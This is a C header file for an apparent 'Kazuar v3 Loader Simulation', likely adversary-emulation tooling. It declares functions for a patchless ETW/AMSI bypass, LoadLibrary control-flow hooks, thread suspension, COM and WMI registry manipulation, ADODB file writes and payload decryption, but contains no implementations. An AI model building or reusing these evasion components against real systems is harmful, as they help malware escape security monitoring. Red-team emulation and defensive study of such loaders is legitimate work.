// global.h — Kazuar v3 Loader Simulation
#pragma once

#include "config.h"
#include <windows.h>
#include <stdio.h>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

// Logging (file + OutputDebugString)
extern HINSTANCE g_hDllInstance;
VOID DebugLog(LPCSTR lpMessage);
VOID DebugLogEx(LPCSTR lpMessage, BOOL bPrintError);
VOID DebugLogW(LPCWSTR lpMessage);
VOID CloseLogFile(void);

// Control Flow Redirection
#ifdef ENABLE_CONTROL_FLOW_REDIRECT
#include <dbghelp.h>
#pragma comment(lib, "dbghelp.lib")

extern LPVOID    g_lpSavedBytes;
extern UINT_PTR  g_pReturnLoadLibrary;
extern UINT_PTR  g_pTargetAddress;
extern UINT_PTR  g_pNearTargetAddress;

extern VOID TargetFunction();

UINT_PTR GetLoadLibraryReturnAddress();
LPVOID   SaveOriginalBytes(LPCVOID lpAddress, SIZE_T cbSize);
LPVOID   SearchTargetAddress(LPCVOID lpStartAddress);
BOOL     HookAtAddress(LPVOID lpAddressToPatch, LPVOID pTargetAddress);
BOOL     UnhookAtAddress(LPCVOID lpSavedBytes, LPVOID lpAddressToPatch, SIZE_T cbSize);
VOID     MainRedirectTargetFunction();
#endif

// Patchless ETW/AMSI Bypass
#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
typedef NTSTATUS(NTAPI* PFN_NtContinue)(PCONTEXT, BOOLEAN);

extern PVOID g_pNtTraceControl;
extern PVOID g_pAmsiScanBuffer;

BOOL SetupPatchlessBypass(BOOL bEtw, BOOL bAmsi);
#endif

// Thread Suspension
#ifdef ENABLE_THREAD_SUSPEND
BOOL SuspendOtherThreads();
BOOL ResumeOtherThreads();
#endif

// COM Shell Folder Create
#ifdef ENABLE_COM_FOLDER
#include <exdisp.h>
#include <oleauto.h>
BOOL CreateFolderViaCOM(LPCWSTR wszNamespace, LPCWSTR wszFolderName);
#endif

// WMI Registry Operations
#ifdef ENABLE_WMI_REGISTRY
#include <wbemidl.h>
#pragma comment(lib, "wbemuuid.lib")
BOOL CopyADODBStreamRegistration(void);
BOOL RegisterCOMClass(LPCWSTR wszClsid, LPCWSTR wszAssemblyPath);
#endif

// ADODB.Stream File Write
#ifdef ENABLE_ADODB_WRITE
BOOL WriteFileViaADODB(LPCWSTR wszFilePath, const BYTE* pData, DWORD cbData);
#endif

// COM Class Activation
#ifdef ENABLE_COM_ACTIVATE
BOOL ActivateCOMClasses(void);
#endif

// Payload Decryption
#ifdef ENABLE_DECRYPT_PAYLOAD
BOOL DecryptPayloadFile(LPCWSTR wszInputPath, BYTE** ppDecrypted, DWORD* pcbDecrypted);
void FreeDecryptedPayload(BYTE* pDecrypted);
#endif
